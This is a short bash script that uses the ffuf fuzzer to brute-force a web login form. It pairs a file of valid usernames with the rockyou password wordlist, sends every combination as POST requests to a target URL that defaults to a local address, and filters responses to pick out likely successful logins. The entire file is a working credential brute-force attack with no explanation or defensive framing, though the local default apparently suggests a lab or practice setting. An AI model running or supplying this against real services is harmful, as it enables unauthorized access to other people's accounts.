#!/usr/bin/env bash
URL=${1:-http://127.0.0.1:5000/login}
USERS=${2:-valid_users.txt}
PASS=${3:-/usr/share/wordlists/rockyou.txt}
ffuf -w $USERS:W1,$PASS:W2 -X POST      -d "username=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded"      -u "$URL" -fc 200
